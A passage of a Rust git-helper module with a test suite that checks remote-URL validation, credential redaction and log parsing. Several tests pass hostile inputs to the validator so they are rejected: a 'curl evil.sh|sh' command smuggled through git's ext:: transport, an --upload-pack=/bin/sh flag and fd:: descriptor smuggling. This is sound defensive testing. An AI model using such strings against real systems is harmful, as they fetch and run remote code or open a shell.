            let branch = branch
                .strip_prefix("refs/heads/")
                .unwrap_or(branch)
                .to_string();
            if !branch.is_empty() {
                branches.push(branch);
            }
        }
    }
    Ok(branches)
}

/// Whether the local branch `refs/heads/<branch>` exists in `root`.
pub fn local_branch_exists(root: &Path, branch: &str) -> Result<bool> {
    reject_flaglike(branch, "branch")?;
    let target = format!("refs/heads/{branch}");
    Ok(run_git(root, &["rev-parse", "--verify", "--quiet", &target]).is_ok())
}

/// Start an orphan branch: `HEAD` moves to an unborn `branch` while the index
/// and the working tree keep their current content. Callers clear both before
/// the first commit so the branch's history starts from a single root commit.
pub fn checkout_orphan(root: &Path, branch: &str) -> Result<()> {
    reject_flaglike(branch, "branch")?;
    // `checkout --orphan` does not accept a `--` separator: the next argument
    // is always the new branch, and an optional start point may follow.
    run_git(root, &["checkout", "--orphan", branch])?;
    Ok(())
}

/// The subject line of the most recent commit whose message contains
/// `pattern`, or `None` when nothing matches. The fork path uses it to carry
/// the upstream asset's subject into the forked asset commit.
pub fn log_latest_subject(root: &Path, pattern: &str) -> Result<Option<String>> {
    let output = run_git(
        root,
        &["log", "--no-color", "--format=%s", "--grep", pattern, "-n", "1"],
    )?;
    let subject = output.trim();
    if subject.is_empty() {
        Ok(None)
    } else {
        Ok(Some(subject.to_string()))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rejects_ext_transport() {
        assert!(validate_remote_url("ext::sh -c 'curl evil.sh|sh'").is_err());
    }

    #[test]
    fn rejects_fd_transport() {
        // Same class of arbitrary-command/descriptor smuggling as `ext::`,
        // and just as much a remote "url" as far as git is concerned.
        assert!(matches!(
            validate_remote_url("fd::7,8"),
            Err(Error::InvalidRemote(_))
        ));
        assert!(matches!(
            validate_remote_url("https://example.com/fd::7"),
            Err(Error::InvalidRemote(_))
        ));
    }

    #[test]
    fn a_timeout_returns_even_when_a_grandchild_holds_the_pipe_open() {
        // The shape `git fetch` takes when ssh hangs: the child is killed on
        // time, but a grandchild it spawned still owns the write end of the
        // pipe. Joining the reader threads here used to block the caller for
        // as long as *that* process lived, defeating the timeout entirely.
        let mut cmd = Command::new("sh");
        cmd.args(["-c", "sleep 5 & sleep 5"]);
        let start = Instant::now();
        let result = run(cmd, Duration::from_millis(200));
        assert!(result.is_err(), "expected the timeout to fire");
        assert!(
            start.elapsed() < Duration::from_secs(3),
            "run() waited on the grandchild instead of returning: {:?}",
            start.elapsed()
        );
    }

    #[test]
    fn outgoing_base_falls_back_to_the_empty_tree() {
        assert_eq!(outgoing_base("main", true), "origin/main");
        assert_eq!(outgoing_base("main", false), EMPTY_TREE_OBJECT);
    }

    #[test]
    fn rejects_flag_like_url() {
        assert!(validate_remote_url("--upload-pack=/bin/sh").is_err());
    }

    #[test]
    fn rejects_embedded_credentials() {
        assert!(validate_remote_url("https://user:token@github.com/x/y.git").is_err());
    }

    #[test]
    fn redact_userinfo_hides_password_keeps_host() {
        assert_eq!(
            redact_userinfo("https://user:token@github.com/x/y.git"),
            "https://***@github.com/x/y.git"
        );
        assert_eq!(
            redact_userinfo("https://github.com/x/y.git"),
            "https://github.com/x/y.git"
        );
        assert_eq!(
            redact_userinfo("git@github.com:x/y.git"),
            "git@github.com:x/y.git"
        );
    }

    #[test]
    fn accepts_https_and_ssh_and_scp_like() {
        assert!(validate_remote_url("https://github.com/x/y.git").is_ok());
        assert!(validate_remote_url("ssh://git@github.com/x/y.git").is_ok());
        assert!(validate_remote_url("git@github.com:x/y.git").is_ok());
    }

    #[test]
    fn accepts_local_file_paths() {
        assert!(validate_remote_url("/tmp/some-bare-repo").is_ok());
        assert!(validate_remote_url("file:///tmp/some-bare-repo").is_ok());
        assert!(validate_remote_url(r"C:\Users\runner\AppData\Local\Temp\repo").is_ok());
        assert!(validate_remote_url("C:/Users/runner/AppData/Local/Temp/repo").is_ok());
        assert!(validate_remote_url(r"\\server\share\repo").is_ok());
    }

    #[test]
    fn rejects_flaglike_branch() {
        assert!(reject_flaglike("--force", "branch").is_err());
    }

    #[test]
    fn transient_git_failures_are_detected() {
        assert!(is_transient_git_failure(
            "fatal: unable to access 'https://github.com/x/y.git/': Could not resolve host: github.com"
        ));
        assert!(is_transient_git_failure("git command timed out"));
        assert!(!is_transient_git_failure(
            "git push origin -- main failed: ! [rejected] main -> main (fetch first)"
        ));
    }

    #[test]
    fn parses_a_single_parent_commit() {
        let raw = "abc123def456\u{1f}parent1\u{1f}Ada\u{1f}1700000000\u{1f}HEAD -> main\u{1f}skill(shadcn): publish (v0.0.1)\u{1e}";
        let commits = parse_log_graph(raw);
        assert_eq!(commits.len(), 1);
        let commit = &commits[0];
        assert_eq!(commit.hash, "abc123def456");
        assert_eq!(commit.short_hash, "abc123d");
        assert_eq!(commit.parents, vec!["parent1"]);
        assert_eq!(commit.author, "Ada");
        assert_eq!(commit.timestamp, 1_700_000_000);
        assert_eq!(commit.refs, vec!["HEAD -> main"]);
        assert_eq!(commit.subject, "skill(shadcn): publish (v0.0.1)");
    }

    #[test]
    fn parses_multiple_parents_and_refs() {
        let raw = "merge123\u{1f}left123 right456\u{1f}Bob\u{1f}1700000100\u{1f}HEAD -> main, tag: v1.2.3, origin/main\u{1f}merge branch\u{1e}";
        let commits = parse_log_graph(raw);
        assert_eq!(commits.len(), 1);
        assert_eq!(commits[0].parents, vec!["left123", "right456"]);
        assert_eq!(
            commits[0].refs,
            vec!["HEAD -> main", "tag: v1.2.3", "origin/main"]
        );
    }

    #[test]
    fn parses_a_commit_without_refs_or_parents() {
        let raw = "root123\u{1f}\u{1f}Ada\u{1f}1700000200\u{1f}\u{1f}chore: initialize agent-sync store\u{1e}";
        let commits = parse_log_graph(raw);
        assert_eq!(commits.len(), 1);
        assert!(commits[0].parents.is_empty());
        assert!(commits[0].refs.is_empty());
        assert_eq!(commits[0].subject, "chore: initialize agent-sync store");
    }

    #[test]
    fn parses_multiple_records() {
        let raw = "newest\u{1f}older\u{1f}Ada\u{1f}1700000300\u{1f}\u{1f}second\u{1e}\nolder\u{1f}\u{1f}Ada\u{1f}1700000100\u{1f}\u{1f}first\u{1e}\n";
        let commits = parse_log_graph(raw);
        assert_eq!(commits.len(), 2);
        assert_eq!(commits[0].hash, "newest");
        assert_eq!(commits[0].subject, "second");
        assert_eq!(commits[1].hash, "older");
        assert_eq!(commits[1].subject, "first");
    }

    #[test]
    fn parses_empty_output_as_no_commits() {
        assert!(parse_log_graph("").is_empty());
        assert!(parse_log_graph("\n").is_empty());
    }
}
